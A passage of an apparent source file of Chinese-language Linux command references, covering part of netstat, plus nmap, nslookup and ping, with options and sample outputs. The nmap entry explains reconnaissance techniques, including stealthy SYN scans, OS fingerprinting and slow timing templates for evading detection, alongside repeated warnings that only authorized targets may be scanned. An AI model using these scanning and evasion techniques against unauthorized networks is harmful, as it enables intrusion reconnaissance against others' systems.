输出中 Proto 为 udp 或 udp6，State 列通常为空，因为 UDP 是无连接的协议，没有 TCP 那样的状态机。

**查看指定端口上的连接**

netstat 的输出可以交给 grep 做进一步过滤，这里筛选 80 端口。

```bash
netstat -tulnp | grep :80
```

输出只保留本地或远端端口包含 80 的行，快速确认 Web 服务是否在监听以及由哪个进程提供。端口过滤也可用 grep 加更精确的锚点，避免误匹配到包含 80 的其他数字。

**显示进程信息**

-p 把每个套接字关联到具体的进程，排障端口冲突时不可或缺。

```bash
sudo netstat -tnp
```

输出多出 PID/Program name 一列。需要查看其他用户进程的归属时必须用管理员权限，否则对应位置显示为连字符；这一列的信息并不完全可靠，进程退出但套接字尚未关闭时也可能残留显示。

**显示扩展信息**

-e 追加用户和 inode 等扩展字段。

```bash
netstat -tne
```

输出会多出 User 列（套接字所有者的用户名或 UID）和 Inode 列，需要把连接和进程文件描述符对应起来时会用到。写两次 -ee 可得到最详细的信息。

**查看每种协议的统计汇总**

-s 输出各协议的 SNMP 风格统计数据。

```bash
netstat -s
```

输出按 Ip、Icmp、Tcp、Udp 等协议分组，列出转发报文数、输入报文数、重传次数、主动打开与被动打开次数等计数。配合 -t 或 -u 可只看特定协议，适合从协议层面评估网络健康状况。

**查看内核路由表**

-r 显示路由表，效果与 route -e 一致。

```bash
netstat -rn
```

输出包含 Destination、Gateway、Genmask、Flags、MSS、Window、irtt、Iface 等列，加 -n 可避免把网关地址解析成主机名，各列含义与 route 命令一致。

**查看网络接口统计**

-i 显示各接口的收发包概况。

```bash
netstat -i
```

输出：

```
Kernel Interface table
Iface      MTU    RX-OK RX-ERR RX-DRP RX-OVR    TX-OK TX-ERR TX-DRP TX-OVR Flg
enp0s3     1500   124531      0      0      0    98712      0      0      0 BMRU
lo        65536      320      0      0      0      320      0      0      0 LRU
```

各列含义与 ifconfig -s 相同，RX-OK 和 TX-OK 是成功收发的包数，RX-ERR、RX-DRP、TX-ERR 等是错误和丢弃的包数，Flg 是接口标志。加 -e 可切换为类似 ifconfig 的详细输出。

**查看组播组成员**

-g 显示各接口加入的 IPv4 和 IPv6 组播组。

```bash
netstat -g
```

输出按接口列出加入的组播地址，用于确认组播应用是否正确加入了目标组。

**查看伪装连接**

-M 列出经 NAT 伪装的连接。

```bash
netstat -M
```

输出展示被伪装的连接及其对应的原始地址映射，在排查 NAT 网关上的连接问题时有用。加 -n 可以让地址以数字形式呈现。

**持续刷新显示**

-c 让选定信息每秒刷新一次，实现简单的动态监控。

```bash
netstat -c -tn
```

屏幕会不断刷新 TCP 连接的状态变化，按 Ctrl+C 结束。想观察连接建立和关闭的动态过程时很方便。

**显示连接相关的定时器**

-o 添加定时器信息。

```bash
netstat -no
```

输出中每条连接会多出一列如 `timer:(keepalive,120sec,0)` 的信息，表示 keepalive 定时器将在 120 秒后触发，括号里依次是定时器类型、剩余时间和重传次数；常见类型还有 on、off 和 timewait，用于分析连接的保活与重传行为。

**注意工具的定位**

netstat 属于较早一代的网络工具集，现代系统推荐用 ss 查看套接字、用 ip route 查看路由、用 ip -s link 查看接口统计、用 ip maddr 查看组播地址。ss 在连接很多时速度更快，能显示的信息也更丰富。

```bash
netstat -tulnp
ss -tulnp
```

两条命令的输出内容大体对应，但 ss 的列格式和状态表述略有不同。尽管 netstat 已被标记为过时且在部分新发行版中不再默认安装，它凭借直观的选项和丰富的资料，在运维实践中依然被广泛使用。''',
  ),
  LinuxCommand(
    name: 'nmap',
    category: CategoryId.network,
    function: '发现网络上的主机并探测其端口服务与操作系统信息',
    basicUsage: '''```bash
nmap [扫描类型] [选项] <目标>
```

nmap 是网络发现与安全审计的工具。给它一个目标（一个 IP、一段网段或一个域名），它会发送精心构造的探测包，根据对方的回应判断哪些主机在线、开放了哪些端口、每个端口上跑着什么服务和版本，甚至推测对方是什么操作系统。它既能扫单台机器，也能扫整个网段，是网络管理员做资产盘点和运维排查的常用手段。

输出的核心是一张端口表，列出端口号、协议、状态、服务名和版本。端口状态有几种：`open` 表示有应用在该端口监听并接受连接；`closed` 表示没有应用监听，但主机是可达的；`filtered` 表示有防火墙或过滤设备挡住了探测，nmap 无法判断端口到底开没开；`unfiltered` 表示端口有响应但 nmap 分不清开闭。理解这几种状态是读懂扫描结果的基础。

nmap 提供多种扫描方式，最经典的是 SYN 半开扫描：只发 SYN 包、收到回应后不完成三次握手就结束，因此不会在目标上留下完整连接日志，速度快且相对隐蔽，但通常需要 root 权限才能发送原始报文。普通用户可用 TCP connect 扫描，它走完整的系统调用，兼容性好但更容易被记录。除此之外还有 UDP 扫描、主机发现的 Ping 扫描、版本探测、操作系统识别等能力，配合定时模板和输出格式选项可以适应不同场景。

必须严肃强调：未经授权对他人网络或主机进行扫描，在很多国家和地区都属于违法行为，可能触犯计算机信息系统安全相关法律，并违反服务条款与道德规范。扫描本身也可能造成目标服务负载升高甚至中断。因此你只能在自己拥有、管理，或已获得明确书面授权的目标上使用 nmap；对企业内网做扫描要先走审批流程，对公网任意地址扫描尤其要谨慎。本文所有示例都默认目标是授权范围内的合法对象。''',
    options: '''- `-sS`：TCP SYN 扫描，也称半开扫描。它只完成三次握手的前两步，不建立完整连接，速度快、较隐蔽，需要 root 权限。这是 nmap 默认的 TCP 扫描方式（在有权限时）。

- `-sT`：TCP connect 扫描。它调用系统 connect 完成完整的三次握手，无需特殊权限，兼容所有平台，但因为连接完整建立，更容易被目标日志记录。

- `-sU`：UDP 扫描。用于探测 UDP 端口，如 DNS、SNMP。UDP 无连接，判断依据是 ICMP 不可达响应，因此速度慢且结果不如 TCP 准确。

- `-sP`：Ping 扫描，只做主机发现，判断目标是否在线，不扫端口。适合先快速确认网段里哪些主机存活。

- `-sV`：版本探测。在发现开放端口后进一步探测运行在上面的应用名称和版本号，例如识别出 OpenSSH 8.9p1、Apache 2.4.52。

- `-O`：操作系统检测。通过 TCP/IP 协议栈的指纹特征推测目标操作系统及内核版本，如 Linux 5.x、Windows 11。

- `-A`：全面扫描，等价于同时启用 OS 检测、版本探测、脚本扫描和 traceroute，信息最全但耗时也最长，且会更明显地暴露扫描行为。

- `-p <端口>`：指定扫描的端口，如 `-p 22,80,443` 或范围 `-p 1-1000`。加 `-p-` 表示扫描 1 到 65535 全部端口，非常耗时。

- `--top-ports <数量>`：只扫描最常见的前 N 个端口，依据 nmap 的统计概率挑选，用较少时间覆盖最可能开放的服务。

- `-F`：快速模式，只扫描 100 个最常见的端口，比默认扫描更快，适合初步摸底。

- `-T0` 到 `-T5`：定时模板，从慢到快共六档。`-T0` 极慢用于规避检测，`-T3` 是默认，`-T4` 较快且稳定，常用于授权的内网扫描，`-T5` 极快但易丢包和触发告警。

- `-Pn`：跳过主机发现，直接把目标当作在线进行端口扫描。当目标禁 ping、导致默认主机发现失败时，用它强制继续。

- `-n`：禁止反向 DNS 解析，直接用 IP 显示，避免解析带来的延迟和干扰。

- `-v`：详细模式，输出更多过程信息；`-vv` 更详细。排查扫描为何得到某结果、或想看更完整的过程时有用。

- `-oN <文件>`：把结果以普通文本格式保存，便于人阅读；`-oX <文件>` 输出 XML 格式，便于程序解析；`-oG <文件>` 输出便于 grep 的单行格式。三种可同时用于一次扫描。

- `--open`：只显示被判定为 open 或 likely open 的端口，隐藏 closed 和 filtered 的端口，让结果更聚焦。

- `-6`：启用 IPv6 扫描，用于扫描 IPv6 地址的目标。

- `-iL <文件>`：从文件读取目标列表，每行一个 IP 或网段，适合批量扫描。

- `--exclude <目标>`：从扫描范围中排除指定目标，避免误扫某些重要主机；多个用逗号分隔，也可用 `--excludefile` 从文件读取。''',
    examples: '''**对单台主机做服务版本探测**

这是最典型的版本探测命令，下面逐字段解释输出。

```bash
nmap -sV 192.168.1.10
```

输出：

```
Starting Nmap 7.94 ( https://nmap.org ) at 2024-01-15 10:30 CST
Nmap scan report for 192.168.1.10
Host is up (0.00045s latency).
Not shown: 995 closed tcp ports (reset)
PORT     STATE  SERVICE  VERSION
22/tcp   open   ssh      OpenSSH 8.9p1 Ubuntu 3ubuntu0.1 (Ubuntu Linux; protocol 2.0)
80/tcp   open   http     Apache httpd 2.4.52 ((Ubuntu))
443/tcp  open   ssl/https
MAC Address: 00:11:22:33:44:55 (VMware)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Nmap done: 1 IP address (1 host up) scanned in 1.52 seconds
```

逐字段解释：第一行 `Starting Nmap` 给出 nmap 版本和开始时间。`Nmap scan report for` 是本次扫描的目标；`Host is up (0.00045s latency)` 表示主机在线，括号内是往返延迟，延迟越低说明网络越近或越快。`Not shown: 995 closed tcp ports (reset)` 说明有 995 个端口被判定为关闭（收到 RST）而未在表中列出。

端口表四列：`PORT` 是端口和协议，`22/tcp` 即 TCP 22 端口；`STATE` 是状态，这里都是 `open`；`SERVICE` 是 nmap 根据端口和探测结果判断的服务名；`VERSION` 是探测到的具体版本，如 OpenSSH 8.9p1、Apache 2.4.52，443 端口因未取到详细版本只显示 ssl/https。`MAC Address` 行给出目标的 MAC 地址及由 OUI 推测的厂商（VMware）。`Service Info` 汇总服务推断出的操作系统和 CPE 标识。最后 `Nmap done` 是统计行，说明扫描了 1 个 IP、1 台在线，耗时 1.52 秒。

**执行默认的 TCP 扫描**

不加扫描类型时，nmap 以有权限时的默认方式扫描最常见端口。

```bash
nmap 192.168.1.10
```

输出列出开放端口表及 Nmap done 统计行，但不做版本探测，SERVICE 列只给出推测的服务名。

**使用 SYN 半开扫描**

-sS 是默认的高效扫描方式，这里显式写出便于理解其原理。

```bash
sudo nmap -sS 192.168.1.10
```

原理是：nmap 向目标端口发一个 SYN 包；若收到 SYN+ACK，说明端口开放，若收到 RST 说明关闭；无论哪种，nmap 都不发送最后的 ACK 来完成握手，因此目标上不会留下一次完整的 TCP 连接记录，这就是"半开"的由来。它速度快、较隐蔽，但需要 root 权限来构造原始报文。

**用 TCP connect 扫描作为无权限替代**

-sT 走完整的系统调用，普通用户也能用。

```bash
nmap -sT 192.168.1.10
```

结果与 -sS 类似，但每次探测都建立完整连接，更容易被目标系统的日志记下，速度也略慢。适合没有 root 权限的场合。

**扫描 UDP 端口**

-sU 用来发现 UDP 服务。

```bash
sudo nmap -sU -p 53,161 192.168.1.10
```

输出示例：

```
PORT    STATE  SERVICE
53/udp  open   domain
161/udp closed snmp
```

UDP 扫描靠等待 ICMP 端口不可达来判断，速度慢；open 表示有响应，closed 通常收到 ICMP 不可达。结果不如 TCP 扫描可靠。

**只做主机发现**

-sP 快速判断哪些主机在线。

```bash
nmap -sP 192.168.1.0/24
```

输出列出在线主机的 IP 和 MAC：

```
Nmap scan report for 192.168.1.1
Host is up (0.00032s latency).
MAC Address: 00:11:22:33:44:55 (Router)
Nmap done: 256 IP addresses (12 hosts up) scanned in 2.10 seconds
```

适合先摸清网段内存活主机，再针对具体目标深入扫描。

**识别操作系统**

-O 根据协议栈指纹推测目标系统。

```bash
sudo nmap -O 192.168.1.10
```

输出包含：

```
Device type: general purpose
Running: Linux 4.X|5.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5
OS details: Linux 4.15 - 5.8
```

OS details 是最终的推测结果；指纹识别依赖目标至少有一个开放和一个关闭端口，因此常与端口扫描一起做。

**执行全面扫描**

-A 一次性开启版本、OS、脚本和路由追踪。

```bash
sudo nmap -A 192.168.1.10
```

输出最丰富，除端口表外还包含 OS 猜测、服务 CPE、NSE 脚本结果和 TRACEROUTE 段。注意 -A 动静较大，只应对授权目标使用。

**扫描指定的端口**

用 -p 精确控制要检测的端口。

```bash
nmap -p 22,80,443 192.168.1.10
```

输出只列出这三个端口的状态：

```
PORT    STATE  SERVICE
22/tcp  open   ssh
80/tcp  open   http
443/tcp closed https
```

**扫描全部端口**

-p- 覆盖 1 到 65535 所有端口。

```bash
nmap -p- 192.168.1.10
```

能发现开在非标准高位端口上的服务，但要发约六万多次探测，耗时较长，建议配合 -T4 提升速度。

**扫描最常见的端口**

--top-ports 按概率挑选高频端口。

```bash
nmap --top-ports 100 192.168.1.10
```

只扫描统计上最常开放的 100 个端口，用较少时间获得较高的覆盖率。

**使用快速模式**

-F 是扫描前 100 个端口的快捷写法。

```bash
nmap -F 192.168.1.10
```

相当于 `--top-ports 100`，适合时间有限时先做初步摸底。

**使用定时模板控制速度**

-T4 是内网授权扫描中常用的平衡选择。

```bash
sudo nmap -T4 192.168.1.0/24
```

相比默认 -T3 更快。-T0、 -T1 速度极慢用于规避检测，-T5 极快但容易丢包和触发防火墙告警；提速要权衡准确性和隐蔽性。

**目标禁 ping 时强制扫描**

-Pn 跳过主机发现，直接扫端口。

```bash
nmap -Pn -p 80,443 192.168.1.10
```

即使目标屏蔽了 ICMP、默认流程判定其不在线，-Pn 也会把它当作在线继续扫描端口，避免漏掉主机。

**禁止反向 DNS 解析**

-n 让输出只显示 IP，不用等待解析。

```bash
nmap -n -sP 192.168.1.0/24
```

主机发现结果里的地址保持数字形式，速度更快；不加 -n 时 nmap 会尝试反查域名，可能在无 DNS 的环境里拖慢扫描。

**用详细模式观察扫描过程**

-v 或 -vv 输出更多过程细节。

```bash
sudo nmap -vv -sS -p 1-100 192.168.1.10
```

会打印扫描阶段、探测包和时序信息，便于理解扫描为何得到某个结果，排查异常时使用。

**把结果保存为多种格式**

三种输出格式可同时在一次扫描中生成。

```bash
nmap -sV -oN result.txt -oX result.xml -oG result.grep 192.168.1.10
```

result.txt 便于人阅读，result.xml 便于程序解析导入其他工具，result.grep 是便于 grep 抽取的单行格式。

**只显示开放的端口**

--open 让结果更聚焦。

```bash
nmap --open -p 1-1000 192.168.1.10
```

输出中只保留 open 状态的端口，closed 和 filtered 的都被隐藏，查看大量端口时更清爽。

**扫描 IPv6 目标**

-6 启用 IPv6。

```bash
nmap -6 -sV 2001:db8::10
```

对 IPv6 地址做版本探测，输出格式与 IPv4 类似，但地址为 IPv6 形式。

**从文件读取目标并排除特定主机**

-iL 批量指定目标，--exclude 剔除不想扫的。

```bash
nmap -iL targets.txt --exclude 192.168.1.1,192.168.1.2
```

targets.txt 中每行一个 IP 或网段，nmap 依次扫描，但会跳过被排除的两个地址。批量扫描前务必再次确认所有目标都在授权范围内。''',
  ),
  LinuxCommand(
    name: 'nslookup',
    category: CategoryId.network,
    function: '向 DNS 名称服务器查询域名信息并支持交互式操作',
    basicUsage: '''```bash
nslookup [-选项] [名称 | -] [服务器]
```

nslookup 用来向 DNS 名称服务器查询域名相关的信息，它有两种工作模式。非交互模式下，把要查询的域名作为第一个参数直接写在命令行上，例如 nslookup example.com，它会打印出结果就退出，这种一次一查的形式很适合放进脚本。交互模式则是在不带任何参数、或者第一个参数是减号并带上服务器地址时进入，此时会出现一个 `>` 提示符，你可以连续输入多个域名反复查询，也可以在里面切换服务器、更改查询类型，最后输入 exit 退出。

一次典型的非交互查询会先显示两段服务器信息，再给出答案。`Server:` 后面是本次查询实际使用的 DNS 服务器名称，`Address:` 后面是它的 IP 地址和服务端口（通常是 53），这两行告诉你结果是谁给的。紧接着常见的 `Non-authoritative answer:` 表示这个答案不是由该域的权威服务器直接给出的，而是某台服务器从缓存中取出的非权威应答；只有当直接询问权威服务器时，这行提示才会消失。再往下才是具体的 `Name:` 和 `Address:` 等记录内容。

查询类型默认为 A，也就是取 IPv4 地址；要查别的记录可以用 -type 或 -querytype 指定，例如 MX、NS、TXT、AAAA、SOA、ANY 等。给一个 IP 地址作为查询对象时，它会自动去做反向解析，返回对应的主机名。服务器默认取 /etc/resolv.conf 中配置的解析器，也可以在域名后面再写一个地址临时指定别的服务器，用来对比不同 DNS 的解析是否一致。此外还可以控制超时、重试、递归开关、端口、调试输出等，以便在网络排障时观察更细的过程。''',
    options: '''- `-type=类型`：指定要查询的资源记录类型，默认 A。可选值包括 A（IPv4 地址）、AAAA（IPv6 地址）、MX（邮件交换）、NS（权威服务器）、TXT（文本）、SOA（起始授权）、CNAME（别名）、PTR（反向指针）、ANY（全部）等。它也常写作 -querytype=类型，两者等价。

- `-querytype=类型`：与 -type 完全同义，用来指定查询类型。交互模式里对应的设置命令是 set type=类型。

- `-class=类别`：指定查询类别，常用 IN（Internet，默认）、CH（Chaos）、HS（Hesiod）以及 ANY（通配）。类别决定所查信息所属的协议组，交互模式下用 set class=类别 修改。

- `-server=服务器`：指定要查询的名称服务器。在多数实现里更常见的写法是把服务器作为第二个位置参数（如 nslookup example.com 8.8.8.8）；部分实现支持 -server=地址 的写法。进入交互模式后，可以用 server 命令随时把当前服务器切换到另一台。

- `-debug`：打开调试输出，显示服务器返回的完整应答报文以及查询过程中的中间报文。输出会比较冗长，适合排查应答细节。

- `-d2`：开启更详细的二级调试模式，打印比 -debug 更多的处理信息，用于深入分析 nslookup 自身的解析行为。

- `-vc`：强制使用虚拟电路（TCP）向服务器发送请求，而不是默认的 UDP。交互模式下用 set vc 设置，默认关闭。

- `-tcp`：部分版本提供的写法，作用与 -vc 相同，同样是用 TCP 进行查询。传统手册中正式列出的选项名是 -vc，遇到 -tcp 时可按 -vc 理解。

- `-norecurse`：关闭递归请求，告诉服务器若自己没有数据就不要替你去向其他服务器查询，只返回权威答案或参考信息。交互模式下用 set norecurse，默认行为是递归开启。

- `-domain=名称`：设置搜索列表为指定名称。对于点数不足、未以点结尾的查询名，nslookup 会依次追加搜索列表中的域去尝试解析。

- `-port=端口`：指定查询使用的名称服务器端口，默认 53。测试监听在非标准端口上的服务器时用它。

- `-timeout=秒数`：设置等待应答的初始超时时间，单位为秒。服务器响应慢时可以适当调大。

- `-retry=次数`：设置查询失败后的重试次数。网络不稳定时增加重试可以提高成功率。

- `-silent`：静默模式，不显示开头的相关提示与警告信息，只保留查询结果。在脚本中解析输出时可以让结果更干净。''',
    examples: '''**查询域名的 IP 地址并读懂输出**

最常用的一次性查询。输出包含服务器信息、是否权威的提示和最终答案。

```bash
nslookup www.example.com
```

输出：

```
Server:         192.168.1.1
Address:        192.168.1.1#53

Non-authoritative answer:
Name:   www.example.com
Address: 93.184.215.14
```

逐行解释：`Server: 192.168.1.1` 是本次查询使用的 DNS 服务器；`Address: 192.168.1.1#53` 是该服务器的 IP 与端口，#53 表示 DNS 服务端口；空行之后的 `Non-authoritative answer:` 表示答案来自缓存而非该域的权威服务器；`Name:` 是查到的名称，`Address:` 是返回的 IPv4 地址。若直接询问权威服务器，这行 Non-authoritative 提示就不会出现。

**向指定服务器查询**

在域名后追加服务器地址，可以对比不同 DNS 的解析结果。

```bash
nslookup example.com 8.8.8.8
```

输出：

```
Server:         8.8.8.8
Address:        8.8.8.8#53

Non-authoritative answer:
Name:   example.com
Address: 93.184.215.14
```

这里 Server 与 Address 都变成了 8.8.8.8，说明应答来自指定的公共 DNS。

**查询 MX 邮件记录**

用 -type 指定记录类型，查看域名的邮件服务器配置。

```bash
nslookup -type=MX example.com
```

输出：

```
Server:         192.168.1.1
Address:        192.168.1.1#53

Non-authoritative answer:
example.com     MX preference = 10, mail exchanger = mail.example.com
example.com     MX preference = 20, mail exchanger = mail2.example.com
```

preference 是优先级（数值越小越优先），mail exchanger 是邮件服务器主机名。

**查询 NS 权威服务器**

确认某个域由哪些服务器负责解析。

```bash
nslookup -type=NS example.com
```

输出（节选答案部分）：

```
Non-authoritative answer:
example.com     nameserver = a.iana-servers.net
example.com     nameserver = b.iana-servers.net
```

nameserver 后面就是该域的权威域名服务器。

**查询 TXT 文本记录**

TXT 常用于 SPF 策略和域名所有权验证。

```bash
nslookup -type=TXT example.com
```

输出（节选）：

```
Non-authoritative answer:
example.com     text = "v=spf1 -all"
```

text 后面引号里的内容就是 TXT 记录值。

**查询 AAAA 记录**

确认域名是否配置了 IPv6 地址。

```bash
nslookup -querytype=AAAA example.com
```

输出（节选）：

```
Non-authoritative answer:
Name:   example.com
Address: 2606:2800:21f:cb07:6820:80da:af6b:8b2c
```

返回的 Address 是一个 IPv6 地址。

**反向查询 IP 地址**

把 IP 作为查询对象，nslookup 会自动做 PTR 反向解析。

```bash
nslookup 8.8.8.8
```

输出（节选）：

```
Non-authoritative answer:
8.8.8.8.in-addr.arpa    name = dns.google
```

name 后面就是该地址对应的主机名。反向解析不一定存在，查不到时会提示找不到记录。

**查询所有记录**

用 ANY 类型一次列出服务器愿意返回的全部记录。

```bash
nslookup -type=ANY example.com
```

输出会同时包含 A、AAAA、NS、SOA、MX、TXT 等多种记录。需要注意不少服务器会限制或精简 ANY 查询的返回内容，实际条数因服务器而异。

**进入交互模式连续查询**

不带任何参数直接运行即可进入交互模式，使用默认服务器。

```bash
nslookup
```

进入后显示 `>` 提示符，可以依次输入域名查询，输入 exit 退出。典型会话如下：

```
> www.example.com
Server:         192.168.1.1
Address:        192.168.1.1#53

Non-authoritative answer:
Name:   www.example.com
Address: 93.184.215.14
> exit
```

**用减号加服务器进入交互模式**

第一个参数是减号、第二个参数是服务器时，也会进入交互模式并先把默认服务器切换到它。

```bash
nslookup - 8.8.8.8
```

提示符出现后，后续所有查询都会发往 8.8.8.8，直到用 server 命令再次切换。

**在交互模式中切换类型与服务器**

交互模式支持 set 命令修改状态，适合连续做多组对比查询。

```bash
nslookup
```

交互输入与输出：

```
> set type=MX
> example.com
Non-authoritative answer:
example.com     MX preference = 10, mail exchanger = mail.example.com
> server 8.8.8.8
Default server: 8.8.8.8
Address: 8.8.8.8#53
> exit
```

`set type=MX` 把查询类型改成 MX，`server 8.8.8.8` 把默认服务器切换过去；`lserver` 则总是用最初的服务器去查新服务器的地址。

**查看调试输出**

-debug 会打印完整的应答报文，用于核对细节。

```bash
nslookup -debug example.com
```

输出在常规答案之前会多出一段以 HEADER、QUESTION SECTION、ANSWER SECTION 等标识的原始报文内容，包含 opcode、status、flags 和各段计数，便于判断是否被截断或是否权威。

**查看更详细的二级调试信息**

-d2 比 -debug 输出更多处理过程信息。

```bash
nslookup -d2 example.com
```

输出会包含 nslookup 解析名称、选择服务器、处理应答等各步骤的跟踪信息，内容相当冗长，一般只在深入排查时使用。

**使用 TCP 查询**

-vc 或 -tcp 强制走 TCP，用于应答较大或需要可靠传输的场景。

```bash
nslookup -vc example.com
```

输出格式不变，但请求通过 TCP 连接发送；在只允许 TCP 查询或 UDP 被阻断的网络里，这个选项能避免查询失败。

**关闭递归查询**

-norecurse 让服务器只回答自己权威区内的数据或给出参考信息。

```bash
nslookup -norecurse example.com
```

当被查询服务器对该域不权威时，输出里不会出现 Non-authoritative answer 下的最终地址，而是返回若干 nameserver 参考信息。

**控制端口、超时与重试**

这些选项用于测试非标准端口和网络不稳定的情况。

```bash
nslookup -port=5353 -timeout=10 -retry=3 example.com 127.0.0.1
```

-port 把查询端口改成 5353，-timeout 把超时设为 10 秒，-retry 把重试次数设为 3，最后的 127.0.0.1 指定服务器。适合验证本地搭建的测试 DNS。

**设置搜索域并使用静默模式**

-domain 让点数不足的名称自动追加后缀，-silent 让输出更干净。

```bash
nslookup -domain=example.com -silent www
```

这里 www 会被补全为 www.example.com 再去查询；-silent 去掉开头的提示信息，输出中只保留查询结果，便于脚本解析。''',
  ),
  LinuxCommand(
    name: 'ping',
    category: CategoryId.network,
    function: '利用 ICMP 回显请求测试主机间网络连通性',
    basicUsage: '''```bash
ping [选项] 目标主机
```

ping 是最常用的网络连通性测试工具。它向目标主机发送一串 ICMP 回显请求报文，对方收到后会回送 ICMP 回显应答。通过统计应答是否返回、返回用了多久、有多少包丢失，就能判断两台机器之间是否连通、链路质量如何。只要给出一个域名或 IP 地址，例如 ping www.example.com，它就会持续发包，直到你按 Ctrl+C 中断为止。

每一行的回显信息里藏着几个关键数字。icmp_seq 是报文的序列号，从 1 开始递增，用来把应答和请求对应起来，也能看出有没有丢包或乱序。time 是往返时间，也就是一个包从本机出发到对方再回来的总耗时，单位是毫秒，数值越小说明链路越快。ttl 是 IP 报文的生存时间，每经过一个路由器就减 1，减到 0 就被丢弃，因此它能粗略反映中间经过了多少跳；常见初始值有 64、128、255，用初始值减去收到的值就能估计跳数。网络正常时，同一目标的 time 会比较稳定，首包的时间往往明显偏高，这是因为第一次通信需要先做 ARP 地址解析、查找路由缓存，等这些准备工作完成后后续包就快了。

统计行里的 min、avg、max、mdev 分别是往返时间的最小值、平均值、最大值和平均偏差，mdev 反映波动程度，越稳定网络质量越好。丢包率是直接观察网络状况的窗口，少量丢包可能是临时拥塞，持续丢包则要认真排查。

ping 不通的原因有很多：目标主机关机或网卡故障、中间链路断开、目标或防火墙用 iptables 等规则屏蔽了 ICMP 报文、TTL 在途中被耗尽、DNS 解析失败导致找不到地址，等等。需要注意的是，很多服务器出于安全考虑会禁止 ping，此时 ping 不通并不代表服务不可用，通常要改用 telnet 或 nc 去测具体端口。结束时 ping 会打印一份汇总统计；不指定次数的 ping 不会自己停，按 Ctrl+C 才会停止并显示统计，用 -c 指定次数则可以自动结束。''',
    options: '''- `-c 次数`：指定发送回显请求的次数，达到次数后自动停止并输出统计。这是脚本和自动化测试里最常用的选项，因为不加 -c 的 ping 会一直运行，例如 ping -c 4 192.168.1.1 只发四个包就结束。

- `-i 秒数`：设置两次发包之间的间隔，默认是 1 秒。调大间隔可以降低对网络的扰动，例如 ping -i 2 表示每两秒发一个包；普通用户通常不能把间隔设得小于 0.2 秒，更小的值需要 root 权限。

- `-W 秒数`：设置等待单个应答的超时时间，超过了就认为这个包丢失。网络很慢或延迟很高时适当调大，例如 ping -W 3 表示最多等三秒。

- `-w 秒数`：设置整个 ping 运行的截止时间，无论发出或收到多少包，到点就退出。它和 -c 可以同时使用，谁先满足谁生效，例如 ping -c 10 -w 5 表示最多发十个包，但五秒后无论如何都会停。

- `-s 字节数`：指定每次发送的数据字节数，默认是 56，加上 8 字节 ICMP 头正好是 64 字节。加大数据包可以测试大包在链路上是否能正常传输，例如 ping -s 1472 常用来配合以太网 MTU（1500）验证路径 MTU；注意包太大且中途设备不支持分片时会被丢弃。

- `-M 策略`：设置路径 MTU 发现策略，可选 do、want、dont 三种。do 表示设置不分片标志并探测路径 MTU，want 表示先探测但允许分片，dont 表示不分片也不探测；排查大包不通的问题时经常用到。

- `-Q 服务类型`：设置 ICMP 报文的 IP 服务类型字段（TOS/DSCP），可以用十进制或十六进制表示，例如 ping -Q 0x28 给报文打上特定的 DSCP 标记，用于验证网络设备的 QoS 策略是否生效。

- `-4`：强制使用 IPv4 解析和发送，目标同时有 A 和 AAAA 记录时避免走到 IPv6。例如 ping -4 www.example.com 一定走 IPv4。

- `-6`：强制使用 IPv6。只有目标支持 IPv6、本机也有 IPv6 地址时才有意义，例如 ping -6 ipv6.google.com。

- `-q`：安静模式，只在开始和结束时打印汇总行，不显示每一个回显应答。适合只关心丢包率和平均延迟的场景，例如 ping -c 10 -q host 只输出开头的 PING 行和结尾的统计。

- `-f`：洪泛模式，以极快速度连续发包，每收到一个应答打印一个退格符，丢包则打印一个点，能密集地反映丢包情况。这个模式会产生大量流量，可能造成网络拥塞甚至被当作攻击行为，普通用户通常无权使用，务必只在受控的测试环境中谨慎使用。

- `-D`：在每行输出前打印 UNIX 时间戳（含小数部分），便于把 ping 结果和其他日志按时间对齐，做精确的网络故障分析。

- `-n`：只以数字形式显示 IP 地址，不做反向 DNS 解析。当 DNS 服务器有问题或解析很慢时，加上 -n 可以让输出更快、更纯粹。

- `-R`：记录路由，让沿途路由器把地址写进报文并在返回时打印出来，从而看到包走过的路径（仅 IPv4 有效，且受报文长度限制最多记录若干跳）。例如 ping -R -c 1 host 会附上一行路由记录。

- `-p 模式`：用指定的十六进制字节填充待发报文的数据区，最多 16 字节，例如 ping -p ff host 把数据区填满 0xff。它用于排查与数据内容相关的网络故障，比如某些链路对特定字节序列处理异常。

- `-I 接口或地址`：指定发送报文所用的网卡名或源 IP 地址，例如 ping -I eth0 8.8.8.8 强制从 eth0 发出，多网卡主机上用来验证特定出口的连通性。

- `-t 跳数`：设置 IP 报文的 TTL 值，例如 ping -t 64 host。调小 TTL 可以人为限制包能经过的路由器数量，用来排查路由环路或判断路径长度。''',
    examples: '''**测试连通性并查看完整统计**

最典型的用法是发四个包后自动停止，从回显行和统计行判断链路状况。

```bash
ping -c 4 www.example.com
```

输出：

```
PING www.example.com (93.184.216.34) 56(84) bytes of data.
64 bytes from 93.184.216.34: icmp_seq=1 ttl=56 time=11.6 ms
64 bytes from 93.184.216.34: icmp_seq=2 ttl=56 time=10.8 ms
64 bytes from 93.184.216.34: icmp_seq=3 ttl=56 time=12.1 ms
64 bytes from 93.184.216.34: icmp_seq=4 ttl=56 time=10.9 ms

--- www.example.com ping statistics ---
4 packets transmitted, 4 received, 0% packet loss, time 3004ms
rtt min/avg/max/mdev = 10.800/11.350/12.100/0.520 ms
```

逐行说明：第一行 PING 后的括号里是域名解析出的 IP，56(84) 表示发送 56 字节数据，加上 8 字节 ICMP 头和 20 字节 IP 头共 84 字节。接下来四行是每个应答：64 bytes from 表示收到 64 字节的回显应答（56 字节数据加 8 字节 ICMP 头）；icmp_seq 是序列号，用于对应请求和应答并检查丢包；ttl=56 是收到的生存时间，若对方初始值是 64，可粗略推断中间经过了 8 跳；time=11.6 ms 是往返时间，单位为毫秒。空行后的 statistics 段里，4 packets transmitted 是发出包数，4 received 是收到包数，0% packet loss 是丢包率，time 3004ms 是整次测试历时；最后的 rtt min/avg/max/mdev 分别是往返时间的最小、平均、最大和平均偏差，mdev 越小说明延迟越稳定。注意首包 time 往往偏高，因为首次通信要做 ARP 解析和查找路由缓存；后续包稳定后延迟才反映真实链路状况。

**限制发包次数**

用 -c 指定只发两个包，适合快速确认主机是否在线。

```bash
ping -c 2 192.168.1.1
```

输出：

```
PING 192.168.1.1 (192.168.1.1) 56(84) bytes of data.
64 bytes from 192.168.1.1: icmp_seq=1 ttl=64 time=0.823 ms
64 bytes from 192.168.1.1: icmp_seq=2 ttl=64 time=0.945 ms

--- 192.168.1.1 ping statistics ---
